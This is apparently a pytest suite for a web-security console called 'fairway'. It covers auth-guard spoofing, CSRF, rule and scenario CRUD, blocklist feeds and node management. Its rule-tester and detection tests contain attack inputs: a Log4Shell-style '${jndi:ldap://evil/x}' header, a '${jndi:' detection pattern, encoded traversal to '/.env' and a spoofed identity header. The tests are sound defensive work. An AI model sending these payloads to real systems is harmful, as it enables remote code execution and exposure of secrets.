"""Tests for CrowdSec-style Web Console UI, OIDC auth guard, CSRF, and zero-CDN invariant."""

import os
import re
import sqlite3
import tempfile
import time

from fairway.app import create_app
from fairway.config import Config


def _extract_csrf(html_text: str) -> str:
    m = re.search(r'<meta name="csrf-token" content="([^"]+)"', html_text)
    assert m is not None, "CSRF meta tag not found in HTML"
    return m.group(1)


def test_oidc_auth_guard_rejects_spoofed_and_external_requests(tmp_data_dir):
    cfg = Config.from_env(
        {
            "data_dir": tmp_data_dir,
            "dev_no_auth": False,
            "disable_background": True,
        }
    )
    app = create_app(cfg, start_background=False)
    app.config["TESTING"] = True
    try:
        client = app.test_client()

        # Non-loopback client attempting to spoof X-Forwarded-User -> 401
        r_ext = client.get(
            "/",
            headers={"X-Forwarded-User": "attacker@evil.com"},
            environ_base={"REMOTE_ADDR": "203.0.113.5"},
        )
        assert r_ext.status_code == 401

        # Loopback without OIDC headers -> 401
        r_no_hdr = client.get("/", environ_base={"REMOTE_ADDR": "127.0.0.1"})
        assert r_no_hdr.status_code == 401

        # Loopback WITH X-Forwarded-Email -> 200
        r_ok = client.get(
            "/",
            headers={"X-Forwarded-Email": "admin@example.com"},
            environ_base={"REMOTE_ADDR": "127.0.0.1"},
        )
        assert r_ok.status_code == 200
        assert b"admin@example.com" in r_ok.data

        # /healthz bypasses OIDC guard
        assert client.get("/healthz").status_code == 200
        assert app.config["SESSION_COOKIE_SECURE"] is False
    finally:
        app.extensions["fairway"]["db"].close_all()

    # HTTPS public_url enables SESSION_COOKIE_SECURE in production OIDC mode
    cfg_https = Config.from_env(
        {
            "data_dir": tmp_data_dir,
            "dev_no_auth": False,
            "public_url": "https://fairway.example.com",
            "disable_background": True,
        }
    )
    app_https = create_app(cfg_https, start_background=False)
    try:
        assert app_https.config["SESSION_COOKIE_SECURE"] is True
    finally:
        app_https.extensions["fairway"]["db"].close_all()


def test_all_pages_render_zero_cdn_and_csrf_enforced(client, fairway_ctx):
    pages = [
        "/",
        "/alerts",
        "/decisions",
        "/decisions?tab=blocklists",
        "/logs",
        "/nodes",
        "/blocklists",
        "/rules",
        "/rules?tab=scenarios",
        "/settings",
        "/partials/overview/kpis",
        "/partials/alerts/table",
        "/partials/decisions/table",
        "/partials/logs/table",
        "/partials/nodes/table",
        "/partials/blocklists/grid",
        "/partials/rules/content",
    ]
    cdn_re = re.compile(r'<(?:script|link)[^>]+(?:src|href)=["\']https?://', re.IGNORECASE)

    csrf_token = ""
    for path in pages:
        resp = client.get(path)
        assert resp.status_code == 200, f"{path} returned {resp.status_code}"
        text = resp.get_data(as_text=True)
        assert not cdn_re.search(text), f"External CDN link found in {path}"
        assert "sigaint" not in text.lower(), f"Sigaint branding found in {path}"
        if path == "/":
            csrf_token = _extract_csrf(text)
            assert "savedTheme = 'night'" in text
            assert "[x-cloak]" in text

    # Timeline JSON endpoint
    r_tl = client.get("/api/ui/timeline?range=24h")
    assert r_tl.status_code == 200
    tl = r_tl.get_json()
    assert len(tl["labels"]) == 24

    # CSRF enforced on state-mutating POST
    r_no_csrf = client.post("/decisions", data={"target": "198.51.100.77", "duration_sec": "3600"})
    assert r_no_csrf.status_code == 403

    # Valid CSRF creates manual ban and revokes it
    r_ban = client.post(
        "/decisions",
        data={"target": "198.51.100.77", "duration_sec": "3600", "reason": "ui test"},
        headers={"X-CSRF-Token": csrf_token, "HX-Request": "true"},
    )
    assert r_ban.status_code == 200
    assert "198.51.100.77" in r_ban.get_data(as_text=True)

    dec_id = (
        fairway_ctx["db"]
        .get_fairway_conn()
        .execute("SELECT id FROM decisions WHERE target = '198.51.100.77'")
        .fetchone()["id"]
    )
    r_del = client.delete(
        f"/decisions/{dec_id}",
        headers={"X-CSRF-Token": csrf_token, "HX-Request": "true"},
    )
    assert r_del.status_code == 200
    assert "198.51.100.77" not in r_del.get_data(as_text=True)

    # Live URL Rule Tester decodes double-encoded traversal
    r_test = client.post(
        "/partials/rules/test",
        data={"host": "app.example.com", "url": "/%252e%252e/%252eenv", "ua": "curl/8"},
        headers={"X-CSRF-Token": csrf_token},
    )
    assert r_test.status_code == 200
    body_test = r_test.get_data(as_text=True)
    assert "/.env" in body_test
    assert "Dotenv / Git Exposure Probe" in body_test

    # Alert drawer renders when alert exists
    now = int(time.time())
    with fairway_ctx["db"].fairway_tx() as conn:
        conn.execute(
            """
            INSERT INTO alerts(ip, country, asn_org, scenario, node_name, host, events_count, sample_urls_json, user_agent, ref_ids_json, created_at)
            VALUES ('198.51.100.88', 'US', 'AS15169 GOOGLE', 'rule_env_probe', 'edge-1', 'app.example.com', 1, '["/.env"]', 'curl/8', '["fw-1234abcd"]', ?)
            """,
            (now,),
        )
        alert_id = conn.execute("SELECT last_insert_rowid()").fetchone()[0]
    r_drawer = client.get(f"/partials/alerts/{alert_id}")
    assert r_drawer.status_code == 200
    assert "fw-1234abcd" in r_drawer.get_data(as_text=True)

    # Reject PCRE lookahead regex (incompatible with Caddy Go RE2)
    r_bad_re2 = client.post(
        "/rules/url",
        data={
            "name": "Bad Lookahead",
            "category": "custom",
            "target": "path",
            "match_type": "regex",
            "patterns": "(?!healthz)/admin",
            "action": "instant_ban",
        },
        headers={"X-CSRF-Token": csrf_token, "HX-Request": "true"},
    )
    assert r_bad_re2.status_code == 400

    # Live rule tester handles IPv6 bracketed hosts and Windows backslash traversal
    r_v6 = client.post(
        "/partials/rules/test",
        data={"host": "[::1]:8443", "url": r"/foo\..\.env", "ua": "curl/8"},
        headers={"X-CSRF-Token": csrf_token},
    )
    assert r_v6.status_code == 200
    assert "/.env" in r_v6.get_data(as_text=True)

    # Access logs fast-path exact lookup for Ref ID and IP
    with fairway_ctx["db"].logs_tx() as conn:
        conn.execute(
            """
            INSERT INTO access_logs(ts, node_id, node_name, ip, country, host, method, path, query, status, latency_ms, ua, rule_id, action, ref_id)
            VALUES (?, 'nd_1', 'edge-1', '198.51.100.9', 'US', 'app.example.com', 'GET', '/.env', '', 403, 1, 'curl', 'rule_env_probe', 'blocked', 'fw-cafe1234')
            """,
            (now,),
        )
    r_ref = client.get("/partials/logs/table?q=fw-cafe1234")
    assert r_ref.status_code == 200
    assert "fw-cafe1234" in r_ref.get_data(as_text=True)

    r_ip = client.get("/partials/logs/table?q=198.51.100.9")
    assert r_ip.status_code == 200
    assert "198.51.100.9" in r_ip.get_data(as_text=True)

    # Nodes table surfaces Synced / Lagging ETag status and dropped events badge
    fleet_etag = fairway_ctx["cache"].get_etag()
    with fairway_ctx["db"].fairway_tx() as conn:
        conn.execute(
            """
            INSERT INTO nodes(id, name, api_key_hash, status, last_seen, total_blocked, total_requests, total_dropped, synced_etag, created_at)
            VALUES
              ('nd_sync', 'edge-synced', 'h_sync', 'active', ?, 5, 100, 0, ?, ?),
              ('nd_lag', 'edge-lagging', 'h_lag', 'active', ?, 2, 50, 19, 'v0-oldetag', ?)
            """,
            (now, fleet_etag, now, now, now),
        )
    r_nodes = client.get("/partials/nodes/table")
    assert r_nodes.status_code == 200
    nodes_html = r_nodes.get_data(as_text=True)
    assert f"Synced · {fleet_etag}" in nodes_html
    assert "Lagging · v0-oldetag" in nodes_html
    assert "19 dropped" in nodes_html


def test_rules_and_scenarios_full_crud_presets_and_tester(client, fairway_ctx):
    csrf_token = _extract_csrf(client.get("/rules").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    # 1. Create URL rule with block_and_count threshold/window, methods, include_hosts, header target
    r_create = client.post(
        "/rules/url",
        data={
            "name": "Custom Referer Trap",
            "category": "injection",
            "target": "header",
            "header_name": "Referer",
            "match_type": "contains_ci",
            "patterns": "${jndi:\nspam-bot.invalid",
            "methods": "POST, GET",
            "include_hosts": "*.example.com",
            "exclude_hosts": "exempt.example.com",
            "action": "block_and_count",
            "count_threshold": "5",
            "count_window_sec": "120",
            "ban_duration_sec": "14400",
        },
        headers=hdrs,
    )
    assert r_create.status_code == 200
    assert "Custom Referer Trap" in r_create.get_data(as_text=True)

    row = (
        fairway_ctx["db"]
        .get_fairway_conn()
        .execute("SELECT * FROM url_rules WHERE name = 'Custom Referer Trap'")
        .fetchone()
    )
    assert row is not None
    assert row["target"] == "header"
    assert row["header_name"] == "Referer"
    assert row["count_threshold"] == 5
    assert row["count_window_sec"] == 120
    rule_id = row["id"]

    # 2. Load Edit modal & submit full edit
    r_edit_modal = client.get(f"/partials/rules/url/{rule_id}/edit")
    assert r_edit_modal.status_code == 200
    assert "Custom Referer Trap" in r_edit_modal.get_data(as_text=True)

    r_edit = client.post(
        f"/rules/url/{rule_id}/edit",
        data={
            "name": "Custom Referer Trap v2",
            "category": "injection",
            "target": "header",
            "header_name": "Referer",
            "match_type": "contains_ci",
            "patterns": "${jndi:",
            "methods": "POST",
            "include_hosts": "*.example.com",
            "exclude_hosts": "",
            "action": "instant_ban",
            "ban_duration_sec": "86400",
        },
        headers=hdrs,
    )
    assert r_edit.status_code == 200
    assert "Custom Referer Trap v2" in r_edit.get_data(as_text=True)

    # 3. Clone URL rule (starts in dry_run)
    r_clone = client.post(f"/rules/url/{rule_id}/clone", headers=hdrs)
    assert r_clone.status_code == 200
    assert "Custom Referer Trap v2 (Copy)" in r_clone.get_data(as_text=True)

    # 4. Enhanced Live Rule Tester: matches header rule on POST, skips on GET, shows multiple matches
    r_test_get = client.post(
        "/partials/rules/test",
        data={
            "method": "GET",
            "host": "api.example.com",
            "url": "/",
            "ua": "Mozilla/5.0",
            "header_name": "Referer",
            "header_value": "${jndi:ldap://evil/x}",
        },
        headers=hdrs,
    )
    assert r_test_get.status_code == 200
    assert "No rule matched" in r_test_get.get_data(as_text=True)

    r_test_post = client.post(
        "/partials/rules/test",
        data={
            "method": "POST",
            "host": "api.example.com",
            "url": "/",
            "ua": "Mozilla/5.0",
            "header_name": "Referer",
            "header_value": "${jndi:ldap://evil/x}",
        },
        headers=hdrs,
    )
    assert r_test_post.status_code == 200
    body_post = r_test_post.get_data(as_text=True)
    assert "2 rules matched" in body_post
    assert "Custom Referer Trap v2" in body_post
    assert "Custom Referer Trap v2 (Copy)" in body_post

    # 5. Create, edit, toggle distinct_paths, clone, and delete custom scenario
    assert client.get("/partials/rules/scenarios/new").status_code == 200
    r_sc = client.post(
        "/rules/scenarios",
        data={
            "name": "Portal Auth Strict",
            "kind": "auth_bruteforce",
            "threshold": "4",
            "window_sec": "60",
            "ban_duration_sec": "7200",
            "include_hosts": "portal.example.com",
            "exclude_paths": "/healthz",
            "distinct_paths": "1",
            "ignore_static_assets": "1",
        },
        headers=hdrs,
    )
    assert r_sc.status_code == 200
    assert "Portal Auth Strict" in r_sc.get_data(as_text=True)
    sc_id = (
        fairway_ctx["db"]
        .get_fairway_conn()
        .execute("SELECT id FROM scenarios WHERE name = 'Portal Auth Strict'")
        .fetchone()["id"]
    )
    assert client.get(f"/partials/rules/scenarios/{sc_id}/edit").status_code == 200
    r_sc_tog = client.post(
        f"/rules/scenarios/{sc_id}", data={"toggle": "distinct_paths"}, headers=hdrs
    )
    assert r_sc_tog.status_code == 200
    assert client.post(f"/rules/scenarios/{sc_id}/clone", headers=hdrs).status_code == 200
    assert client.delete(f"/rules/scenarios/{sc_id}", headers=hdrs).status_code == 200

    # 6. Preset Packs modal & 1-click install
    r_presets = client.get("/partials/rules/presets")
    assert r_presets.status_code == 200
    assert "WordPress Hardening" in r_presets.get_data(as_text=True)
    r_inst = client.post("/rules/presets/wordpress/install", headers=hdrs)
    assert r_inst.status_code == 200
    assert "WordPress XML-RPC" in r_inst.get_data(as_text=True)

    # 7. Search/category filter works
    r_flt = client.get("/partials/rules/content?tab=url_rules&category=wordpress&q=xmlrpc")
    assert r_flt.status_code == 200
    assert "WordPress XML-RPC" in r_flt.get_data(as_text=True)
    assert "Dotenv / Git Exposure Probe" not in r_flt.get_data(as_text=True)

    # 8. HTMX YAML import returns 400 on invalid YAML
    r_bad_yaml = client.post(
        "/rules/import",
        data={"yaml_text": "version: 99\n"},
        headers=hdrs,
    )
    assert r_bad_yaml.status_code == 400


def test_first_class_yaml_editing_tab_and_modals(client, fairway_ctx):
    csrf_token = _extract_csrf(client.get("/rules?tab=yaml").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    # 1. YAML Editor tab renders current rules & scenarios YAML
    r_yaml_tab = client.get("/rules?tab=yaml&scope=rules")
    assert r_yaml_tab.status_code == 200
    yaml_page = r_yaml_tab.get_data(as_text=True)
    assert "Declarative YAML Ruleset Editor" in yaml_page
    assert "rule_env_probe" in yaml_page

    # 2. Single URL rule YAML create + edit (pins rule ID) + validation error
    r_add_yaml = client.post(
        "/rules/url/yaml",
        data={
            "yaml_text": """
name: YAML Authored Trap
category: custom
target: path
match_type: prefix
patterns:
  - /secret-yaml-trap
methods: ["POST"]
action: instant_ban
ban_duration_sec: 3600
"""
        },
        headers=hdrs,
    )
    assert r_add_yaml.status_code == 200
    assert "YAML Authored Trap" in r_add_yaml.get_data(as_text=True)

    rule_id = (
        fairway_ctx["db"]
        .get_fairway_conn()
        .execute("SELECT id FROM url_rules WHERE name = 'YAML Authored Trap'")
        .fetchone()["id"]
    )
    r_modal_yaml = client.get(f"/partials/rules/url/{rule_id}/edit?mode=yaml")
    assert r_modal_yaml.status_code == 200
    modal_html = r_modal_yaml.get_data(as_text=True)
    assert "mode: 'yaml'" in modal_html
    assert "/secret-yaml-trap" in modal_html

    r_edit_yaml = client.post(
        f"/rules/url/{rule_id}/edit-yaml",
        data={
            "yaml_text": """
id: ignored_attempt_to_change_id
name: YAML Authored Trap Updated
category: custom
target: path
match_type: prefix
patterns:
  - /secret-yaml-trap-v2
action: instant_ban
ban_duration_sec: 7200
"""
        },
        headers=hdrs,
    )
    assert r_edit_yaml.status_code == 200
    row = (
        fairway_ctx["db"]
        .get_fairway_conn()
        .execute("SELECT name, ban_duration_sec FROM url_rules WHERE id = ?", (rule_id,))
        .fetchone()
    )
    assert row["name"] == "YAML Authored Trap Updated"
    assert row["ban_duration_sec"] == 7200

    # Invalid RE2 regex in single-rule YAML editor returns 400 + inline error retarget
    r_bad_re = client.post(
        f"/rules/url/{rule_id}/edit-yaml",
        data={
            "yaml_text": """
name: Bad RE2
target: path
match_type: regex
patterns:
  - "(?!ok)/admin"
"""
        },
        headers=hdrs,
    )
    assert r_bad_re.status_code == 400
    assert r_bad_re.headers.get("HX-Retarget") == "#edit-rule-yaml-error"

    # 3. Single scenario YAML create & edit
    r_sc_yaml = client.post(
        "/rules/scenarios/yaml",
        data={
            "yaml_text": """
name: YAML Scoped Scenario
kind: 404_probing
threshold: 12
window_sec: 60
distinct_paths: true
include_hosts: ["api.example.com"]
exclude_paths: ["/healthz"]
ban_duration_sec: 3600
"""
        },
        headers=hdrs,
    )
    assert r_sc_yaml.status_code == 200
    sc_id = (
        fairway_ctx["db"]
        .get_fairway_conn()
        .execute("SELECT id FROM scenarios WHERE name = 'YAML Scoped Scenario'")
        .fetchone()["id"]
    )
    r_sc_edit = client.post(
        f"/rules/scenarios/{sc_id}/edit-yaml",
        data={
            "yaml_text": """
name: YAML Scoped Scenario v2
kind: 404_probing
threshold: 8
window_sec: 60
"""
        },
        headers=hdrs,
    )
    assert r_sc_edit.status_code == 200
    assert (
        fairway_ctx["db"]
        .get_fairway_conn()
        .execute("SELECT threshold FROM scenarios WHERE id = ?", (sc_id,))
        .fetchone()["threshold"]
        == 8
    )

    # 4. Full YAML Editor Validate & Apply (scope='rules' preserves blocklists & allowlists!)
    bl_before = fairway_ctx["db"].get_fairway_conn().execute("SELECT COUNT(*) FROM blocklists").fetchone()[0]
    al_before = fairway_ctx["db"].get_fairway_conn().execute("SELECT COUNT(*) FROM allowlists").fetchone()[0]
    rules_only_doc = """
version: 1
url_rules:
  - id: rule_only_one
    name: Only One Rule
    target: path
    match_type: prefix
    patterns: ["/.env"]
    action: instant_ban
scenarios:
  - id: sc_only_one
    name: Only One Scenario
    kind: 404_probing
    threshold: 20
    window_sec: 60
"""
    r_val = client.post(
        "/rules/yaml/validate",
        data={"yaml_text": rules_only_doc, "scope": "rules", "replace": "1"},
        headers=hdrs,
    )
    assert r_val.status_code == 200
    assert "YAML is valid" in r_val.get_data(as_text=True)

    r_apply = client.post(
        "/rules/yaml/apply",
        data={"yaml_text": rules_only_doc, "scope": "rules", "replace": "1"},
        headers=hdrs,
    )
    assert r_apply.status_code == 200
    assert "YAML applied" in r_apply.get_data(as_text=True)
    # Blocklists & allowlists MUST remain untouched when scope='rules'
    assert fairway_ctx["db"].get_fairway_conn().execute("SELECT COUNT(*) FROM blocklists").fetchone()[0] == bl_before
    assert fairway_ctx["db"].get_fairway_conn().execute("SELECT COUNT(*) FROM allowlists").fetchone()[0] == al_before
    assert fairway_ctx["db"].get_fairway_conn().execute("SELECT COUNT(*) FROM url_rules").fetchone()[0] == 1
    assert fairway_ctx["db"].get_fairway_conn().execute("SELECT COUNT(*) FROM scenarios").fetchone()[0] == 1


def test_blocklists_management_full_flow(client, fairway_ctx, monkeypatch):
    db = fairway_ctx["db"]
    csrf_token = _extract_csrf(client.get("/blocklists").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    # 1. Custom trusted_proxy must NOT inflate Cloudflare range count
    now = int(time.time())
    with db.fairway_tx() as conn:
        conn.execute(
            "INSERT INTO allowlists(cidr, kind, note, created_at) VALUES ('198.51.100.0/24', 'trusted_proxy', 'Custom LB', ?)",
            (now,),
        )
    r_bl = client.get("/blocklists")
    assert r_bl.status_code == 200
    bl_html = r_bl.get_data(as_text=True)
    assert "0 ranges" in bl_html
    assert "Check IP against Blocklists" in bl_html

    # 2. Create custom feed with sync_now=1 + duplicate name returns clean 400 toast (not 500)
    monkeypatch.setattr("fairway.feeds._stream_feed_lines", lambda url: ["203.0.113.0/24", "198.51.100.5"])
    r_add = client.post(
        "/blocklists",
        data={
            "name": "Lab Custom Feed",
            "kind": "http",
            "url": "https://feeds.example.test/lab.txt",
            "format": "lines",
            "refresh_minutes": "30",
            "min_score": "0",
            "sync_now": "1",
        },
        headers=hdrs,
    )
    assert r_add.status_code == 200
    assert "Lab Custom Feed" in r_add.get_data(as_text=True)

    r_dup = client.post(
        "/blocklists",
        data={
            "name": "Lab Custom Feed",
            "kind": "http",
            "url": "https://feeds.example.test/dup.txt",
            "format": "lines",
            "refresh_minutes": "30",
            "min_score": "0",
        },
        headers=hdrs,
    )
    assert r_dup.status_code == 400

    feed_row = db.get_fairway_conn().execute(
        "SELECT id, entry_count FROM blocklists WHERE name = 'Lab Custom Feed'"
    ).fetchone()
    assert feed_row is not None and feed_row["entry_count"] == 2
    feed_id = feed_row["id"]

    # 3. Edit modal renders and updates feed cleanly
    r_edit_modal = client.get(f"/partials/blocklists/{feed_id}/edit")
    assert r_edit_modal.status_code == 200
    assert "Lab Custom Feed" in r_edit_modal.get_data(as_text=True)

    r_edit = client.post(
        f"/blocklists/{feed_id}/edit",
        data={
            "name": "Lab Custom Feed v2",
            "kind": "http",
            "url": "https://feeds.example.test/lab-v2.txt",
            "format": "lines",
            "refresh_minutes": "45",
            "min_score": "0",
        },
        headers=hdrs,
    )
    assert r_edit.status_code == 200
    assert "Lab Custom Feed v2" in r_edit.get_data(as_text=True)

    # 4. True CIDR Check IP on /blocklists matches 203.0.113.99 inside 203.0.113.0/24
    r_chk = client.post(
        "/partials/blocklists/check-ip",
        data={"ip": "203.0.113.99"},
        headers=hdrs,
    )
    assert r_chk.status_code == 200
    chk_html = r_chk.get_data(as_text=True)
    assert "Blocked at Edge" in chk_html
    assert "203.0.113.0/24" in chk_html
    assert "Lab Custom Feed v2" in chk_html

    # 5. Pre-enable 24h Impact Preview
    r_prev = client.post(
        "/partials/blocklists/preview",
        data={"kind": "http", "url": "https://feeds.example.test/preview.txt", "format": "lines"},
        headers=hdrs,
    )
    assert r_prev.status_code == 200
    assert "2 CIDRs parsed" in r_prev.get_data(as_text=True)

    # 6. Decisions -> Blocklist Entries performs true CIDR containment search + feed filter
    r_dec_ip = client.get("/decisions?tab=blocklists&q=203.0.113.99")
    assert r_dec_ip.status_code == 200
    dec_html = r_dec_ip.get_data(as_text=True)
    assert "true CIDR containment matches" in dec_html
    assert "203.0.113.0/24" in dec_html
    assert "Allowlist" in dec_html

    r_dec_feed = client.get(f"/decisions?tab=blocklists&feed={feed_id}")
    assert r_dec_feed.status_code == 200
    assert "198.51.100.5/32" in r_dec_feed.get_data(as_text=True)

    # 7. Feed Catalog modal + 1-click install
    r_cat = client.get("/partials/blocklists/catalog")
    assert r_cat.status_code == 200
    assert "FireHOL Level 2" in r_cat.get_data(as_text=True)

    r_inst = client.post("/blocklists/catalog/firehol_l2/install", headers=hdrs)
    assert r_inst.status_code == 200
    assert "FireHOL Level 2" in r_inst.get_data(as_text=True)

    # 8. Blocklists YAML tab validate & apply (preserves url_rules & scenarios)
    rules_before = db.get_fairway_conn().execute("SELECT COUNT(*) FROM url_rules").fetchone()[0]
    r_yaml_tab = client.get("/blocklists?tab=yaml")
    assert r_yaml_tab.status_code == 200
    assert "Blocklists YAML Configuration" in r_yaml_tab.get_data(as_text=True)

    bl_doc = """
version: 1
blocklists:
  - id: only_feed_1
    name: Only Feed 1
    kind: http
    url: https://feeds.example.test/only1.txt
    format: lines
    enabled: true
    refresh_minutes: 60
"""
    r_bl_val = client.post(
        "/blocklists/yaml/validate",
        data={"yaml_text": bl_doc, "replace": "1"},
        headers=hdrs,
    )
    assert r_bl_val.status_code == 200
    assert "YAML is valid" in r_bl_val.get_data(as_text=True)

    r_bl_apply = client.post(
        "/blocklists/yaml/apply",
        data={"yaml_text": bl_doc, "replace": "1"},
        headers=hdrs,
    )
    assert r_bl_apply.status_code == 200
    assert db.get_fairway_conn().execute("SELECT COUNT(*) FROM blocklists").fetchone()[0] == 1
    assert db.get_fairway_conn().execute("SELECT COUNT(*) FROM url_rules").fetchone()[0] == rules_before

    # 9. Sync All Enabled button
    r_sync_all = client.post("/blocklists/sync-all", headers=hdrs)
    assert r_sync_all.status_code == 200
    assert db.get_fairway_conn().execute("SELECT entry_count FROM blocklists WHERE id = 'only_feed_1'").fetchone()[0] == 2


def test_security_engines_filters_drawer_actions_and_enrollment(client, fairway_ctx):
    db = fairway_ctx["db"]
    cache = fairway_ctx["cache"]
    heartbeats = fairway_ctx["heartbeats"]
    csrf_token = _extract_csrf(client.get("/nodes").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    # Even with a brand-new dirty cache (never synced yet), /nodes must compute fleet_etag
    cache.mark_dirty()
    fleet_etag = cache.get_etag()
    assert fleet_etag

    now = int(time.time())
    with db.fairway_tx() as conn:
        conn.execute(
            """
            INSERT INTO nodes(id, name, api_key_hash, status, caddy_version, plugin_version, last_seen, total_blocked, total_requests, total_dropped, synced_etag, created_at)
            VALUES
              ('nd_on', 'edge-eu-01', 'hash_on', 'active', '2.9.0', '0.1.0', ?, 25, 1000, 3, ?, ?),
              ('nd_pend', 'edge-us-02', 'hash_pend', 'pending', '2.9.0', '0.1.0', ?, 0, 0, 0, '', ?),
              ('nd_rev', 'edge-ap-03', 'hash_rev', 'revoked', '2.9.0', '0.1.0', ?, 5, 50, 0, 'v0-old', ?)
            """,
            (now, fleet_etag, now - 3600, now, now - 60, now - 500, now - 7200),
        )
        conn.execute(
            """
            INSERT INTO alerts(ip, country, scenario, node_name, host, events_count, created_at)
            VALUES ('203.0.113.55', 'US', 'rule_env_probe', 'edge-eu-01', 'app.example.com', 1, ?)
            """,
            (now - 30,),
        )
    with db.logs_tx() as conn:
        conn.executemany(
            """
            INSERT INTO access_logs(ts, node_id, node_name, ip, country, host, method, path, query, status, latency_ms, ua, rule_id, action, ref_id)
            VALUES (?, 'nd_on', 'edge-eu-01', '203.0.113.55', 'US', ?, 'GET', '/', '', ?, 2, 'ua', '', ?, '')
            """,
            [
                (now - 40, "app.example.com", 403, "blocked"),
                (now - 20, "app.example.com", 200, "allow"),
            ],
        )

    # 1. Main /nodes page shows convergence, pending banner, block rate, alerts badge, Re-activate label
    r_nodes = client.get("/nodes")
    assert r_nodes.status_code == 200
    html = r_nodes.get_data(as_text=True)
    assert f"Fleet ETag: {fleet_etag}" in html
    assert "Approve All Pending (1)" in html
    assert "Re-activate" in html
    assert "(2.5%)" in html
    assert "1 alerts" in html

    # 2. Health filter + search filter work cleanly
    r_filt = client.get("/partials/nodes/table?health=pending")
    assert r_filt.status_code == 200
    f_html = r_filt.get_data(as_text=True)
    assert "edge-us-02" in f_html
    assert "edge-eu-01" not in f_html

    r_q = client.get("/partials/nodes/table?q=edge-ap-03")
    assert r_q.status_code == 200
    assert "edge-ap-03" in r_q.get_data(as_text=True)
    assert "edge-eu-01" not in r_q.get_data(as_text=True)

    # 3. Node Inspector Slide-Over Drawer renders 24h telemetry, top hosts, and recent alerts
    r_drawer = client.get("/partials/nodes/nd_on")
    assert r_drawer.status_code == 200
    d_html = r_drawer.get_data(as_text=True)
    assert "Security Engine Inspector" in d_html
    assert "app.example.com" in d_html
    assert "203.0.113.55" in d_html
    assert "50.0%" in d_html

    # 4. Approve All Pending approves pending nodes without touching revoked nodes
    r_app_all = client.post("/nodes/approve-all", headers=hdrs)
    assert r_app_all.status_code == 200
    assert db.get_fairway_conn().execute("SELECT status FROM nodes WHERE id = 'nd_pend'").fetchone()[0] == "active"
    assert db.get_fairway_conn().execute("SELECT status FROM nodes WHERE id = 'nd_rev'").fetchone()[0] == "revoked"

    # 5. Reset counters zeroes SQLite + RAM heartbeat overlay
    heartbeats.record("nd_on", 10, 100, dropped_delta=2)
    r_reset = client.post("/nodes/nd_on/reset-counters", headers=hdrs)
    assert r_reset.status_code == 200
    row_on = db.get_fairway_conn().execute(
        "SELECT total_blocked, total_requests, total_dropped FROM nodes WHERE id = 'nd_on'"
    ).fetchone()
    assert (row_on["total_blocked"], row_on["total_requests"], row_on["total_dropped"]) == (0, 0, 0)
    assert heartbeats.get_overlay()["nd_on"]["blocked"] == 0

    # 6. Rotate Key invalidates api_key_hash so node re-enrolls on next 401
    r_rot = client.post("/nodes/nd_on/rotate-key", headers=hdrs)
    assert r_rot.status_code == 200
    new_hash = db.get_fairway_conn().execute("SELECT api_key_hash FROM nodes WHERE id = 'nd_on'").fetchone()[0]
    assert new_hash != "hash_on" and new_hash.startswith("rot_")

    # 7. Delete node clears RAM heartbeat overlay too
    r_del = client.delete("/nodes/nd_on", headers=hdrs)
    assert r_del.status_code == 200
    assert "nd_on" not in heartbeats.get_overlay()

    # 8. Toggle auto-approve directly from /nodes
    r_tog = client.post(
        "/nodes/enrollment",
        data={"action": "toggle_auto"},
        headers={"X-CSRF-Token": csrf_token},
    )
    assert r_tog.status_code == 302
    assert db.get_setting("auto_approve_nodes") == "false"
    # Enroll modal reflects Manual Approval mode
    assert "Manual Approval Required" in client.get("/nodes").get_data(as_text=True)


def test_yaml_unchecked_replace_preserves_existing_rules_and_blocklists(client, fairway_ctx):
    db = fairway_ctx["db"]
    csrf_token = _extract_csrf(client.get("/rules").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    rules_before = db.get_fairway_conn().execute("SELECT COUNT(*) FROM url_rules").fetchone()[0]
    scenarios_before = db.get_fairway_conn().execute("SELECT COUNT(*) FROM scenarios").fetchone()[0]
    bl_before = db.get_fairway_conn().execute("SELECT COUNT(*) FROM blocklists").fetchone()[0]
    assert rules_before >= 1
    assert bl_before >= 1

    # Omitting `replace` (unchecked checkbox) must MERGE/UPSERT rather than wipe
    new_rule_doc = """
version: 1
url_rules:
  - id: rule_merge_preserve
    name: Merged Rule Preserve
    target: path
    match_type: prefix
    patterns: ["/merged-check"]
    action: instant_ban
scenarios: []
"""
    r_val = client.post(
        "/rules/yaml/validate",
        data={"yaml_text": new_rule_doc, "scope": "rules"},
        headers=hdrs,
    )
    assert r_val.status_code == 200
    assert "YAML is valid" in r_val.get_data(as_text=True)

    r_apply = client.post(
        "/rules/yaml/apply",
        data={"yaml_text": new_rule_doc, "scope": "rules"},
        headers=hdrs,
    )
    assert r_apply.status_code == 200
    assert db.get_fairway_conn().execute("SELECT COUNT(*) FROM url_rules").fetchone()[0] == rules_before + 1
    assert db.get_fairway_conn().execute("SELECT COUNT(*) FROM scenarios").fetchone()[0] == scenarios_before

    # Same for blocklists YAML editor: omitting `replace` preserves existing feeds
    new_bl_doc = """
version: 1
blocklists:
  - id: merge_feed_preserve
    name: Merged Feed Preserve
    kind: http
    url: https://feeds.example.test/merged.txt
    format: lines
    enabled: false
    refresh_minutes: 60
"""
    r_bl_val = client.post(
        "/blocklists/yaml/validate",
        data={"yaml_text": new_bl_doc},
        headers=hdrs,
    )
    assert r_bl_val.status_code == 200

    r_bl_apply = client.post(
        "/blocklists/yaml/apply",
        data={"yaml_text": new_bl_doc},
        headers=hdrs,
    )
    assert r_bl_apply.status_code == 200
    assert db.get_fairway_conn().execute("SELECT COUNT(*) FROM blocklists").fetchone()[0] == bl_before + 1


def test_malformed_ints_broad_prefix_and_filter_preservation(client, fairway_ctx):
    db = fairway_ctx["db"]
    csrf_token = _extract_csrf(client.get("/decisions").get_data(as_text=True))
    hdrs = {"X-CSRF-Token": csrf_token, "HX-Request": "true"}

    # Malformed ?p=abc on /decisions must not 500
    r_bad_p = client.get("/decisions?p=abc")
    assert r_bad_p.status_code == 200
    r_bad_p_partial = client.get("/partials/decisions/table?tab=blocklists&p=notanumber")
    assert r_bad_p_partial.status_code == 200

    # Malformed duration_sec on POST /decisions falls back cleanly instead of 500
    r_bad_dur = client.post(
        "/decisions",
        data={"target": "198.51.100.42", "duration_sec": "not-an-int", "reason": "bad dur"},
        headers=hdrs,
    )
    assert r_bad_dur.status_code == 200
